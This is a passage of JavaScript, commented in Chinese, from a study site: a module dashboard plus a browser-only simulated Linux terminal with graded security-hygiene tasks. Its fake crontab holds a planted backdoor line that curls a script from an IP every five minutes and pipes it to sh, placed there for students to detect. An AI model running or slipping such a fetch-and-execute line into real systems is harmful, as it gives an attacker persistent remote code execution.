/* ============================================================
   平台层：模块总览（题库为主驾，其余副驾）
   + 虚练台：本机假终端 + 关卡判分
   这段代码由 index.template.html 内联，依赖 app.js 传入的 DATA / esc。
   ============================================================ */
/* 老地址兜底（2026-12-23）：改造前手机收藏夹、微信里分享出去的都是 #volumes 这类 hash，
   入口换成真实静态页后这些旧链接会停在首页顶上，看着像"东西不见了"。
   这里在载入时就把旧 hash 转到对应的独立页，旧链接照样能到。
   只在根页接管（子页自己带 __LD_ENTRY_MOD__，它们的 hash 是页内定位，别动）。 */
var LD_HASH_MAP = {
  "#plat": "m/plat/", "#bank": "b/", "#security": "s/", "#volumes": "p/",
  "#lab": "l/", "#notes": "m/notes/", "#final": "m/final/",
  "#syllabus": "m/syllabus/", "#resources": "m/resources/", "#wps": "m/wps/",
  "#cloud": "m/cloud/", "#vendors": "m/vendors/", "#method": "m/method/",
  "#import": "m/import/", "#legal": "m/legal/"
};
(function () {
  if (window.__LD_ENTRY_MOD__) return;
  var h = location.hash;
  if (!h || h === "#" || h === "#top") return;
  var to = LD_HASH_MAP[h];
  if (to) location.replace("./" + to);
})();

window.__BOOT_PLATFORM = function (ctx) {
  var DATA = ctx.DATA || {};
  var esc = ctx.esc || function (s) { return String(s == null ? "" : s); };
  var LAB_KEY = "tikuHub.lab.v1";

  /* 独立页地址：根页用 "./"，/m/<模块>/ 深度用 "../../"；老 hash 映射表在文件顶部（全局一份） */
  var LD_ROOT = window.__LD_ENTRY_MOD__ ? "../../" : "./";
  function ldHref(h) {
    if (h == null) return h;
    if (LD_HASH_MAP[h]) return LD_ROOT + LD_HASH_MAP[h];
    return h;
  }

  /* ---------------- 一、模块总览 ---------------- */
  function readLabDone() {
    try { return JSON.parse(localStorage.getItem(LAB_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function labDoneCount() {
    var d = readLabDone(), n = 0;
    Object.keys(d).forEach(function (k) { if (d[k]) n++; });
    return n;
  }
  /* VRP 与 Python 各存自己的 key，这里只读，不依赖 vrp.js / pylab.js 先加载 */
  function vrpDoneCount() {
    try {
      var j = JSON.parse(localStorage.getItem("ld.vrp.v2") || "{}");
      var d = j.done || {}, n = 0;
      Object.keys(d).forEach(function (k) { if (d[k]) n++; });
      return n;
    } catch (e) { return 0; }
  }
  function pyDoneCount() {
    try {
      var j = JSON.parse(localStorage.getItem("ld.py.v1") || "{}");
      var d = j.done || {}, n = 0;
      Object.keys(d).forEach(function (k) { if (d[k]) n++; });
      return n;
    } catch (e) { return 0; }
  }

  function renderPlat() {
    var host = document.getElementById("platGrid");
    if (!host) return;
    var qn = DATA.count || ((DATA.questions || []).length);
    var resN = ((DATA.resources || {}).items || []).length;
    var wpsN = (DATA.wps && DATA.wps.items) ? DATA.wps.items.length : 0;
    var noteN = (DATA.notes && DATA.notes.items) ? DATA.notes.items.length : 0;
    var labN = LAB_TASKS.length + 16 + 8, labDone = labDoneCount() + vrpDoneCount() + pyDoneCount();
    var finSub = (DATA.final && DATA.final.subjects) || [];
    var finPts = 0, finQ = 0, finGot = 0, finRight = 0;
    finSub.forEach(function (s) {
      var st = finOf(s.key);
      finPts += finPtsTotal(s);
      finGot += finPtsDone(s, st);
      finQ += (s.quiz || []).length;
      finRight += finQuizDone(s, st).right;
    });

    var mods = [
      { cls: "build", name: "期末冲刺", tag: "当前优先",
        desc: "Linux、Python、华为路由与交换三科：章节考点一条条勾掌握，配自拟自测题查漏，串到对应题库接着练。",
        num: finSub.length, unit: "科 · 考点 " + finGot + "/" + finPts + " · 自测 " + finRight + "/" + finQ,
        go: "#final", goT: "开始复习" },
      { cls: "main", name: "题库", tag: "主驾 · 第 1 卖点",
        desc: "五例按赛道分好，再按题型抽成卷；答完自动切下一题，答案以原始文档为准，存异的题单独标出来。",
        num: qn, unit: "题", go: "#bank", goT: "进题库" },
      { cls: "build", name: "虚练台", tag: "在建",
        desc: "四个入口：Linux 假终端（查账号、翻日志、改权限、打包、定时任务）+ 华为 VRP 路由交换模拟（VLAN / Trunk / Vlanif / 静态路由 / OSPF / ACL / NAT，三视图与命令缩写照 VRP 来）+ Python 读代码判输出 8 关（切片、range、默认参数、异常、__str__）+ WPS 二级菜单定位 41 题。判分看设备状态与输出，不连真机。",
        num: labN, unit: "关 · 已完成 " + labDone, go: "#lab", goT: "进虚练台" },
      { cls: "sub", name: "资料库", tag: "副驾",
        desc: "资源索引与云库学习资料合在一条搜索里：外链新窗口打开，本地大文件只登记不下载。",
        num: resN + wpsN, unit: "项", go: "#resources", goT: "翻资料" },
      { cls: "sub", name: "记录", tag: "副驾",
        desc: "首屏就是我的做题记录：今天做了多少、近 7 日正确率、场次能删能导出能导入；下面是能查能抄的实操条目。",
        num: noteN, unit: "条笔记", go: "#notes", goT: "看记录" }
    ];

    host.innerHTML = mods.map(function (m) {
      return '<div class="modcard ' + m.cls + '">' +
        '<div class="mc-top"><span class="mc-name">' + esc(m.name) + "</span>" +
        '<span class="mc-tag ' + m.cls + '">' + esc(m.tag) + "</span></div>" +
        '<div class="mc-desc">' + esc(m.desc) + "</div>" +
        '<div class="mc-num"><b>' + m.num + "</b>" + esc(m.unit) + "</div>" +
        '<a class="mc-go" href="' + ldHref(m.go) + '"><span>' + esc(m.goT) + "</span><span>→</span></a>" +
        "</div>";
    }).join("");

    var el = document.getElementById("mLab");
    if (el) el.textContent = labN + " 关 · 完成 " + labDone;
  }

  /* ---------------- 二、虚练台：文件系统 ---------------- */
  function D(c) { return { t: "d", c: c || {} }; }
  function F(lines, mode) { return { t: "f", c: lines, m: mode || "644" }; }

  var FS = D({
    "etc": D({
      "passwd": F([
        "root:x:0:0:root:/root:/bin/bash",
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
        "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
        "student:x:1000:1000:student:/home/student:/bin/bash"
      ], "644"),
      "ssh": D({
        "sshd_config": F([
          "# SSH 服务配置",
          "Port 22",
          "PermitRootLogin no",
          "PasswordAuthentication no",
          "MaxAuthTries 3"
        ], "600")
      }),
      "nginx": D({
        "nginx.conf": F([
          "user www-data;",
          "worker_processes auto;",
          "server { listen 80; }"
        ], "644")
      })
    }),
    "var": D({
      "log": D({
        "auth.log": F([
          "Dec 10 02:11:07 lab sshd[2211]: Failed password for root from 203.0.113.9 port 44112 ssh2",
          "Dec 10 02:11:09 lab sshd[2211]: Failed password for root from 203.0.113.9 port 44118 ssh2",
          "Dec 10 02:11:12 lab sshd[2211]: Failed password for invalid user admin from 203.0.113.9 port 44132 ssh2",
          "Dec 10 02:12:40 lab sshd[2230]: Accepted password for deploy from 10.20.30.5 port 51230 ssh2"
        ], "640"),
        "nginx": D({
          "access.log": F([
            '10.20.30.5 - - [10/Dec/2026:02:12:44 +0800] "GET /index.html HTTP/1.1" 200 512',
            '198.51.100.7 - - [10/Dec/2026:02:13:02 +0800] "GET /admin.php HTTP/1.1" 404 162',
            '198.51.100.7 - - [10/Dec/2026:02:13:05 +0800] "GET /wp-login.php HTTP/1.1" 404 162'
          ], "644")
        })
      })
    }),
    "home": D({
      "student": D({
        "notes.txt": F([
          "考试要点",
          "1. 判分口径以原始文档为准",
          "2. 与文档不一致的题要单独标出来"
        ], "644"),
        "lab": D({
          "report.md": F(["# 实验报告", "- 目标：定位爆破来源 IP", "- 结论：待填"], "644")
        })
      })
    }),
    "opt": D({
      "app": D({
        "server.py": F([
          "import http.server",
          "srv = http.server.HTTPServer(('0.0.0.0', 8080), http.server.SimpleHTTPRequestHandler)",
          "srv.serve_forever()"
        ], "644"),
        "config.yaml": F(["port: 8080", "debug: false"], "644")
      })
    })
  });

  var PS_OUT = [
    "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND",
    "root         1  0.0  0.1 167812 11204 ?        Ss   01:58   0:02 /sbin/init",
    "root       812  0.0  0.2  22134  9880 ?        Ss   01:58   0:00 nginx: master process /usr/sbin/nginx",
    "www-data   813  0.0  0.2  22512  9940 ?        S    01:58   0:00 nginx: worker process",
    "root       901  0.0  0.1  15420  8204 ?        Ss   01:58   0:00 sshd: /usr/sbin/sshd -D",
    "student   2210  0.1  0.3  31288 14012 ?        S    02:10   0:00 python3 /opt/app/server.py"
  ];

  var SS_OUT = [
    "State  Recv-Q Send-Q Local Address:Port  Peer Address:Port Process",
    'LISTEN 0      128    0.0.0.0:22          0.0.0.0:*     users:(("sshd",pid=901,fd=3))',
    'LISTEN 0      128    0.0.0.0:80          0.0.0.0:*     users:(("nginx",pid=812,fd=6))',
    'LISTEN 0      5      0.0.0.0:8080        0.0.0.0:*     users:(("python3",pid=2210,fd=3))'
  ];

  var SVC = {
    nginx: [
      "● nginx.service - A high performance web server and a reverse proxy server",
      "     Loaded: loaded (/lib/systemd/system/nginx.service; enabled; vendor preset: enabled)",
      "     Active: active (running) since Wed 2026-12-10 01:58:12 CST; 14min ago",
      "   Main PID: 812 (nginx)",
      "      Tasks: 2 (limit: 4915)"
    ],
    sshd: [
      "● ssh.service - OpenBSD Secure Shell server",
      "     Loaded: loaded (/lib/systemd/system/ssh.service; enabled; preset: enabled)",
      "     Active: active (running) since Wed 2026-12-10 01:58:11 CST; 14min ago",
      "   Main PID: 901 (sshd)"
    ]
  };

  var CRON = [
    "# m h  dom mon dow   command",
    "@reboot /opt/app/server.py",
    "*/5 * * * * /usr/bin/curl -s http://203.0.113.9/beacon | sh"
  ];

  var LAB_TASKS = [
    {
      id: "uid0", t: "找出系统里 uid=0 的账号",
      brief: "系统里可能藏着不止一个管理员账号。从 <code>/etc/passwd</code> 里把这几个账号挑出来，别一页页翻。",
      hint: "grep ':0:' /etc/passwd —— 第三个字段是 UID，0 就是 root 级别。",
      answer: "grep ':0:' /etc/passwd",
      test: function (c) { return /passwd/.test(c.cmd) && /grep/.test(c.cmd) && /root:x:0:0/.test(c.out); }
    },
    {
      id: "sshd", t: "确认 SSH 还允不允许 root 直登",
      brief: "加固过的机器应该禁掉 root 直登。去 SSH 配置文件里确认 <code>PermitRootLogin</code> 现在是什么值。",
      hint: "grep PermitRootLogin /etc/ssh/sshd_config",
      answer: "grep PermitRootLogin /etc/ssh/sshd_config",
      test: function (c) { return /sshd_config/.test(c.cmd) && /PermitRootLogin\s+no/.test(c.out); }
    },
    {
      id: "brute", t: "从 auth.log 找出爆破来源 IP",
      brief: "有人在撞密码。在 <code>/var/log/auth.log</code> 里把失败的登录捞出来，看是哪个 IP 在试。",
      hint: "grep 'Failed password' /var/log/auth.log",
      answer: "grep 'Failed password' /var/log/auth.log",
      test: function (c) { return /auth\.log/.test(c.cmd) && /203\.0\.113\.9/.test(c.out); }
    },
    {
      id: "port", t: "看谁占着 8080",
      brief: "8080 上跑着一个不认识的进程。用看监听端口的命令，找出占用它的是哪个进程。",
      hint: "ss -lntp（老机器上用 netstat -lntp 也行）",
      answer: "ss -lntp",
      test: function (c) { return /^(ss|netstat)\b/.test(c.cmd) && /8080/.test(c.out) && /python/.test(c.out); }
    },
    {
      id: "svc", t: "确认 nginx 是不是活着",
      brief: "页面打不开，先看服务状态，别急着改配置。",
      hint: "systemctl status nginx",
      answer: "systemctl status nginx",
      test: function (c) { return /systemctl\s+status/.test(c.cmd) && /active \(running\)/.test(c.out); }
    },
    {
      id: "chmod", t: "把 notes.txt 收紧到 640",
      brief: "这个文件里有考试要点，现在同机器谁都能读。改成：属主可读写，同组只读，其他人什么都看不到。",
      hint: "chmod 640 /home/student/notes.txt",
      answer: "chmod 640 /home/student/notes.txt",
      test: function (c) { return c.state.mode640 === true; }
    },
    {
      id: "tar", t: "把 lab 目录打成一个包",
      brief: "交实验报告前先把整个 <code>~/lab</code> 打成 <code>lab.tgz</code>，用 gzip 压缩。",
      hint: "tar czf ~/lab.tgz ~/lab",
      answer: "tar czf ~/lab.tgz ~/lab",
      test: function (c) { return c.state.tgz === true; }
    },
    {
      id: "cron", t: "查有没有来路不明的定时任务",
      brief: "有的后门不常驻进程，靠 cron 定时回连，机器一重启就复活。把你的定时任务列出来看。",
      hint: "crontab -l —— 注意那条 curl 到陌生 IP 的。",
      answer: "crontab -l",
      test: function (c) { return /crontab\s+-l/.test(c.cmd) && /203\.0\.113\.9/.test(c.out); }
    }
  ];

  /* ---------------- 三、虚练台：终端 ---------------- */
  var LB = { cwd: "/home/student", cur: 0, hist: [], hi: -1, state: {}, done: readLabDone() };

  function joinPath(base, p) {
    if (!p) return base;
    var s = String(p);
    if (s === "~") return "/home/student";
    if (s.indexOf("~/") === 0) s = "/home/student/" + s.slice(2);
    var abs = s.charAt(0) === "/" ? s : (base === "/" ? "/" + s : base + "/" + s);
    var parts = abs.split("/"), out = [];
    for (var i = 0; i < parts.length; i++) {
      var seg = parts[i];
      if (!seg || seg === ".") continue;
      if (seg === "..") { out.pop(); continue; }
      out.push(seg);
    }
    return "/" + out.join("/");
  }
  function nodeAt(p) {
    var n = FS, parts = p.split("/").filter(Boolean);
    for (var i = 0; i < parts.length; i++) {
      if (!n || n.t !== "d" || !n.c[parts[i]]) return null;
      n = n.c[parts[i]];
    }
    return n;
  }
  function shortP(p) {
    if (p === "/home/student") return "~";
    if (p.indexOf("/home/student/") === 0) return "~/" + p.slice(14);
    return p;
  }
  function pad(s, n) { s = String(s); while (s.length < n) s += " "; return s; }

  function runCmd(line) {
    var raw = String(line || "").trim();
    if (!raw) return { out: "", err: "" };
    var argv = raw.match(/(?:[^\s"']+|"[^"]*"|'[^']*')+/g) || [];
    argv = argv.map(function (a) { return a.replace(/^["']|["']$/g, ""); });
    var cmd = argv[0], args = argv.slice(1);

    if (cmd === "help") {
      return { out: [
        "可用命令：",
        "  pwd                     当前目录",
        "  ls [-l] [路径]          列目录",
        "  cd <路径>               进目录（cd 回 ~）",
        "  cat <文件>              看内容",
        "  head -n N <文件>        看前 N 行",
        "  tail -n N <文件>        看后 N 行",
        "  grep [-i] 关键词 文件   按行筛",
        "  find <路径> -name 名称  按名找文件",
        "  whoami / id / uname -a  身份与系统",
        "  ps aux                  进程表",
        "  ss -lntp                监听端口（= netstat -lntp）",
        "  systemctl status <服务> 服务状态（nginx / sshd）",
        "  chmod 640 <文件>        改权限",
        "  tar czf <目标> <源>     打包",
        "  crontab -l              看定时任务",
        "  clear                   清屏"
      ].join("\n") };
    }
    if (cmd === "clear") return { clear: true, out: "" };
    if (cmd === "pwd") return { out: LB.cwd };
    if (cmd === "whoami") return { out: "student" };
    if (cmd === "id") return { out: "uid=1000(student) gid=1000(student) groups=1000(student),27(sudo)" };
    if (cmd === "uname") return { out: "Linux lab 6.6.0-24-generic #24-Ubuntu SMP x86_64 GNU/Linux" };
    if (cmd === "echo") return { out: args.join(" ") };

    if (cmd === "ls") {
      var long = args.indexOf("-l") > -1 || args.indexOf("-la") > -1 || args.indexOf("-al") > -1;
      var target = args.filter(function (a) { return a.charAt(0) !== "-"; })[0];
      var p = target ? joinPath(LB.cwd, target) : LB.cwd;
      var nd = nodeAt(p);
      if (!nd) return { err: "ls: 无法访问 '" + target + "': 没有那个文件或目录" };
      if (nd.t === "f") return { out: p.split("/").pop() };
      var names = Object.keys(nd.c).sort();
      if (!names.length) return { out: "" };
      if (!long) return { out: names.join("  ") };
      return { out: names.map(function (n) {
        var x = nd.c[n], isD = x.t === "d";
        return (isD ? "drwxr-xr-x" : "-rw-" + (x.m === "640" ? "r-----" : "r--r--")) +
          " 1 student student " + pad(isD ? 4096 : (x.c ? (x.c.join("\n").length + 1) : 0), 6) +
          " Dec 10 02:10 " + n + (isD ? "/" : "");
      }).join("\n") };
    }

    if (cmd === "cd") {
      var d = args[0] || "~";
      var np = joinPath(LB.cwd, d);
      var nn = nodeAt(np);
      if (!nn) return { err: "cd: " + d + ": 没有那个文件或目录" };
      if (nn.t !== "d") return { err: "cd: " + d + ": 不是目录" };
      LB.cwd = np;
      return { out: "" };
    }

    if (cmd === "cat" || cmd === "head" || cmd === "tail") {
      var fileArg = args.filter(function (a) { return a.charAt(0) !== "-" && !/^\d+$/.test(a); })[0];
      if (!fileArg) return { err: cmd + ": 缺少文件名" };
      var fp = joinPath(LB.cwd, fileArg), fn = nodeAt(fp);
      if (!fn || fn.t !== "f") return { err: cmd + ": " + fileArg + ": 没有那个文件" };
      var lines = fn.c.slice();
      if (cmd !== "cat") {
        var ni = args.indexOf("-n");
        var num = ni > -1 ? parseInt(args[ni + 1], 10) : 10;
        lines = cmd === "head" ? lines.slice(0, num) : lines.slice(-num);
      }
      return { out: lines.join("\n") };
    }

    if (cmd === "grep") {
      var ign = args.indexOf("-i") > -1;
      var rest = args.filter(function (a) { return a !== "-i"; });
      var pat = rest[0], gfile = rest[1];
      if (!pat || !gfile) return { err: "用法：grep [-i] 关键词 <文件>" };
      var gp = joinPath(LB.cwd, gfile), gn = nodeAt(gp);
      if (!gn || gn.t !== "f") return { err: "grep: " + gfile + ": 没有那个文件" };
      var re;
      try { re = new RegExp(pat, ign ? "i" : ""); } catch (e) { re = new RegExp(pat.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), ign ? "i" : ""); }
      var hit = gn.c.filter(function (l) { return re.test(l); });
      return hit.length ? { out: hit.join("\n") } : { out: "", err: "" };
    }

    if (cmd === "find") {
      var start = args[0] && args[0].charAt(0) !== "-" ? args[0] : ".";
      var ni2 = args.indexOf("-name");
      var pat2 = ni2 > -1 ? args[ni2 + 1] : "*";
      var sp = joinPath(LB.cwd, start), sn = nodeAt(sp);
      if (!sn) return { err: "find: '" + start + "': 没有那个文件或目录" };
      var glob = new RegExp("^" + pat2.replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$");
      var acc = [];
      (function walk(nd2, path) {
        Object.keys(nd2.c).forEach(function (k) {
          var child = nd2.c[k], cp = path === "/" ? "/" + k : path + "/" + k;
          if (glob.test(k)) acc.push(cp);
          if (child.t === "d") walk(child, cp);
        });
      })(sn, sp);
      return { out: acc.length ? acc.join("\n") : "", err: acc.length ? "" : "find: 没找到匹配项" };
    }

    if (cmd === "ps") return { out: PS_OUT.join("\n") };
    if (cmd === "ss" || cmd === "netstat") {
      if (args.indexOf("-lntp") < 0 && args.indexOf("-tnlp") < 0 && args.indexOf("-lnt") < 0 && args.length) {
        return { out: SS_OUT.join("\n") };
      }
      return { out: SS_OUT.join("\n") };
    }

    if (cmd === "systemctl") {
      var svc = args[args.length - 1];
      if (!SVC[svc]) return { err: "Unit " + svc + ".service could not be found." };
      return { out: SVC[svc].join("\n") };
    }

    if (cmd === "chmod") {
      var mode = args[0], cf = args[1];
      if (!mode || !cf) return { err: "用法：chmod <权限> <文件>" };
      var cp2 = joinPath(LB.cwd, cf), cn = nodeAt(cp2);
      if (!cn || cn.t !== "f") return { err: "chmod: " + cf + ": 没有那个文件" };
      cn.m = mode;
      if (/^0?640$/.test(mode) && /notes\.txt$/.test(cp2)) LB.state.mode640 = true;
      return { out: "" };
    }

    if (cmd === "tar") {
      var zf = null, srcs = [];
      for (var i = 0; i < args.length; i++) {
        var a = args[i];
        if (/^-[a-z]*f$/.test(a) || a === "-cf" || a === "-czf" || a === "czf" || a === "cf") {
          zf = args[i + 1]; i++;
        } else if (/^-/.test(a)) { /* flags */ }
        else srcs.push(a);
      }
      if (!zf || !srcs.length) return { err: "用法：tar czf <目标> <源目录>" };
      var sp2 = joinPath(LB.cwd, srcs[0]), sn2 = nodeAt(sp2);
      if (!sn2) return { err: "tar: " + srcs[0] + ": 无法访问：没有那个文件或目录" };
      var tgt = joinPath(LB.cwd, zf);
      LB.state.tgz = /lab\.tgz$/.test(tgt);
      return { out: "tar: 正在收 " + srcs[0] + " → " + shortP(tgt) + "（gzip）" };
    }

    if (cmd === "crontab") {
      if (args.indexOf("-l") > -1) return { out: CRON.join("\n") };
      return { err: "本虚练台只支持 crontab -l" };
    }

    if (cmd === "history") {
      return { out: LB.hist.map(function (h, i) { return pad(i + 1, 4) + "  " + h; }).join("\n") };
    }

    return { err: "command not found: " + cmd + "（试 help）" };
  }

  /* ---------------- 四、虚练台：渲染与交互 ---------------- */
  var TERM_MAX = 160;

  function termEl() { return document.getElementById("labTerm"); }
  function push(html, cls) {
    var t = termEl();
    if (!t) return;
    var d = document.createElement("div");
    d.className = cls || "";
    d.innerHTML = html;
    t.appendChild(d);
    while (t.children.length > TERM_MAX) t.removeChild(t.firstChild);
    t.scrollTop = t.scrollHeight;
  }

  function renderLabList() {
    var host = document.getElementById("labList");
    if (!host) return;
    host.innerHTML = LAB_TASKS.map(function (tk, i) {
      var done = !!LB.done[tk.id];
      return '<div class="lt-item' + (i === LB.cur ? " on" : "") + (done ? " done" : "") +
        '" data-lt="' + i + '"><span class="lt-dot">✓</span><span class="lt-n">' +
        (i + 1 < 10 ? "0" : "") + (i + 1) + '</span><span class="lt-t">' + esc(tk.t) + "</span></div>";
    }).join("");
    var p = document.getElementById("labProg");
    if (p) p.textContent = labDoneCount() + " / " + LAB_TASKS.length;
    var box = document.getElementById("labList");
    if (box && !box._bound) {
      box._bound = true;
      box.addEventListener("click", function (e) {
        var it = e.target.closest ? e.target.closest("[data-lt]") : null;
        if (!it) return;
        LB.cur = parseInt(it.getAttribute("data-lt"), 10) || 0;
        renderLabList();
        renderBrief();
        var inp = document.getElementById("labCmd");
        if (inp) inp.focus();
      });
    }
  }

  function renderBrief() {
    var box = document.getElementById("labBrief");
    if (!box) return;
    var tk = LAB_TASKS[LB.cur];
    if (!tk) { box.innerHTML = ""; return; }
    var done = !!LB.done[tk.id];
    box.innerHTML = '<div class="lb-ti">第 ' + (LB.cur + 1) + " 关 · " + esc(tk.t) +
      (done ? ' <span style="color:var(--brand);font-size:12px">已通过</span>' : "") + "</div>" +
      "<div>" + tk.brief + "</div>" +
      '<div class="lb-row"><button class="lb-btn" id="labHint">给点提示</button>' +
      '<button class="lb-btn" id="labSkip">看下一关</button></div>' +
      '<div class="lb-ans" id="labAns">参考做法：<b>' + esc(tk.answer) + "</b>（照着敲一遍，别只背）</div>";
    var h = document.getElementById("labHint"), a = document.getElementById("labAns");
    if (h) h.addEventListener("click", function () { a.classList.add("show"); push('<span class="lb-tip">提示：' + esc(tk.hint) + "</span>", "lb-tip"); });
    var s = document.getElementById("labSkip");
    if (s) s.addEventListener("click", function () { LB.cur = (LB.cur + 1) % LAB_TASKS.length; renderLabList(); renderBrief(); });
    var wh = document.getElementById("labWhere");
    if (wh) wh.textContent = shortP(LB.cwd);
  }

  function markDone(tk) {
    if (LB.done[tk.id]) return;
    LB.done[tk.id] = true;
    try { localStorage.setItem(LAB_KEY, JSON.stringify(LB.done)); } catch (e) {}
    push('<span class="lb-ok">✓ 第 ' + (LB.cur + 1) + " 关通过：" + esc(tk.t) + "</span>", "lb-ok");
    renderLabList(); renderBrief(); renderPlat();
    var next = -1;
    for (var i = LB.cur + 1; i < LAB_TASKS.length; i++) { if (!LB.done[LAB_TASKS[i].id]) { next = i; break; } }
    if (next < 0) for (var j = 0; j < LAB_TASKS.length; j++) { if (!LB.done[LAB_TASKS[j].id]) { next = j; break; } }
    if (next > -1) {
      setTimeout(function () {
        LB.cur = next; renderLabList(); renderBrief();
        push('<span class="lb-dim">下一关：' + esc(LAB_TASKS[next].t) + "</span>", "lb-dim");
      }, 900);
    } else {
      push('<span class="lb-ok">8 关全过。这只是最小可用的一层，后面接真机、接更细的判定再说。</span>', "lb-ok");
    }
  }

  function exec(line) {
    var t = termEl();
    if (!t) return;
    push('<span class="lb-cmd"><span class="ps">student@lab:' + esc(shortP(LB.cwd)) + "$</span> " + esc(line) + "</span>", "lb-cmd");
    var r = runCmd(line);
    if (r.clear) { t.innerHTML = ""; return; }
    if (r.out) push('<span class="lb-out">' + esc(r.out) + "</span>", "lb-out");
    if (r.err) push('<span class="lb-err">' + esc(r.err) + "</span>", "lb-err");
    var wh = document.getElementById("labWhere");
    if (wh) wh.textContent = shortP(LB.cwd);
    var tk = LAB_TASKS[LB.cur];
    /* 判分对所有还没过的关都跑一遍：命令对得上哪一关就过哪一关，不用先选中 */
    var hitIdx = -1;
    LAB_TASKS.forEach(function (x, idx) {
      if (LB.done[x.id]) return;
      if (hitIdx > -1) return;
      var c = { cmd: String(line).trim().toLowerCase(), out: (r.out || "") + "\n" + (r.err || ""), state: LB.state };
      var ok = false;
      try { ok = x.test(c); } catch (e) {}
      if (ok) hitIdx = idx;
    });
    if (hitIdx > -1) {
      LB.cur = hitIdx;
      markDone(LAB_TASKS[hitIdx]);
    }
  }

  function initLab() {
    var form = document.getElementById("labForm");
    if (!form) return;
    var inp = document.getElementById("labCmd");
    push('<span class="lb-dim">Lab v0.1 · 不连真机，命令只在页面里跑。输入 help 看能用什么。</span>', "lb-dim");
    push('<span class="lb-tip">先做第 1 关：把 uid=0 的账号找出来。</span>', "lb-tip");
    form.addEventListener("submit", function (e) {
      e.preventDefault();
      var v = inp.value;
      inp.value = "";
      if (!v.trim()) return;
      LB.hist.push(v.trim());
      if (LB.hist.length > 60) LB.hist.shift();
      LB.hi = LB.hist.length;
      exec(v);
    });
    inp.addEventListener("keydown", function (e) {
      if (e.key === "ArrowUp") {
        e.preventDefault();
        if (!LB.hist.length) return;
        LB.hi = Math.max(0, LB.hi - 1);
        inp.value = LB.hist[LB.hi] || "";
      } else if (e.key === "ArrowDown") {
        e.preventDefault();
        LB.hi = Math.min(LB.hist.length, LB.hi + 1);
        inp.value = LB.hist[LB.hi] || "";
      }
    });
    var hb = document.getElementById("labHelp");
    if (hb) hb.addEventListener("click", function () { exec("help"); });
    var cb = document.getElementById("labClear");
    if (cb) cb.addEventListener("click", function () { var t = termEl(); if (t) t.innerHTML = ""; });
    var rb = document.getElementById("labReset");
    if (rb) rb.addEventListener("click", function () {
      LB.done = {}; LB.state = {}; LB.cwd = "/home/student"; LB.cur = 0;
      try { localStorage.removeItem(LAB_KEY); } catch (e) {}
      var t = termEl(); if (t) t.innerHTML = "";
      push('<span class="lb-dim">已重置：进度、文件权限、打包状态都回到初始。</span>', "lb-dim");
      renderLabList(); renderBrief(); renderPlat();
    });
  }

  /* ---------------- 期末冲刺：三科考点 + 自测 ---------------- */
  var FIN_KEY = "ld.final.v1";
  var FIN = (DATA.final && DATA.final.subjects) || [];
  var FIN_CUR = 0;

  function finAll() {
    try { return JSON.parse(localStorage.getItem(FIN_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function finOf(key) {
    var all = finAll(), o = all[key];
    if (!o || typeof o !== "object") o = {};
    if (!o.p) o.p = {};
    if (!o.q) o.q = {};
    return o;
  }
  function finPut(key, obj) {
    var all = finAll();
    all[key] = obj;
    try { localStorage.setItem(FIN_KEY, JSON.stringify(all)); } catch (e) {}
  }
  function finPtsTotal(s) {
    var n = 0;
    (s.chapters || []).forEach(function (c) { n += (c.p || []).length; });
    return n;
  }
  function finPtsDone(s, st) {
    var n = 0;
    (s.chapters || []).forEach(function (c) {
      (c.p || []).forEach(function (_, i) { if (st.p[c.t + "#" + i]) n++; });
    });
    return n;
  }
  function finQuizDone(s, st) {
    var right = 0;
    (s.quiz || []).forEach(function (q, i) {
      var v = st.q[i];
      if (typeof v === "number" && v === q.a) right++;
    });
    return { right: right };
  }

  function renderFinTabs() {
    var host = document.getElementById("finTabs");
    if (!host) return;
    host.innerHTML = FIN.map(function (s, i) {
      var st = finOf(s.key), q = finQuizDone(s, st);
      return '<button data-fin="' + i + '" class="' + (i === FIN_CUR ? "on" : "") + '">' +
        esc(s.name) + "<small>考点 " + finPtsDone(s, st) + "/" + finPtsTotal(s) +
        " · 自测 " + q.right + "/" + (s.quiz || []).length + "</small></button>";
    }).join("");
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var b = e.target.closest ? e.target.closest("[data-fin]") : null;
        if (!b) return;
        FIN_CUR = parseInt(b.getAttribute("data-fin"), 10) || 0;
        renderFinTabs(); renderFinBody();
      });
    }
  }

  function renderFinBody() {
    var host = document.getElementById("finBody");
    if (!host) return;
    var s = FIN[FIN_CUR];
    if (!s) { host.innerHTML = ""; return; }
    var st = finOf(s.key);
    var tot = finPtsTotal(s), done = finPtsDone(s, st), qz = finQuizDone(s, st);
    var pct = tot ? Math.round(done / tot * 100) : 0;

    var head = '<div class="finhead"><span class="fh-sub">' + esc(s.sub || "") + (s.src ? "｜" + esc(s.src) : "") + "</span>" +
      "<span>掌握考点 <b>" + done + "</b>/" + tot + "</span>" +
      '<span class="finbar"><i style="width:' + pct + '%"></i></span>' +
      "<span>自测答对 <b>" + qz.right + "</b>/" + (s.quiz || []).length + "</span>" +
      '<span class="finops"><button data-freset="q">重做自测</button><button data-freset="all">清空本科</button></span></div>';

    var left = (s.chapters || []).map(function (c) {
      var ps = (c.p || []).map(function (p, i) {
        var k = c.t + "#" + i, on = !!st.p[k];
        return '<div class="finpt' + (on ? " on" : "") + '" data-fk="' + esc(k) + '"><span class="fp-box">✓</span><span class="fp-t">' + esc(p) + "</span></div>";
      }).join("");
      return '<div class="finch"><h4>' + esc(c.t) + "<span>" + (c.p || []).length + " 条</span></h4>" + ps + "</div>";
    }).join("");

    var right = (s.quiz || []).map(function (q, qi) {
      var picked = st.q[qi];
      var opts = (q.o || []).map(function (o, oi) {
        var cls = "fq-opt";
        if (typeof picked === "number") {
          if (oi === q.a) cls += " ok";
          else if (oi === picked) cls += " bad";
        }
        return '<button class="' + cls + '" data-fqi="' + qi + '" data-fqo="' + oi + '">' +
          '<span class="ol">' + String.fromCharCode(65 + oi) + "</span><span>" + esc(o) + "</span></button>";
      }).join("");
      var why = typeof picked === "number"
        ? '<div class="fq-why on">' + (picked === q.a ? "<b>对。</b>" : "<b>错。</b>") + esc(q.why || "") + "</div>"
        : '<div class="fq-why"></div>';
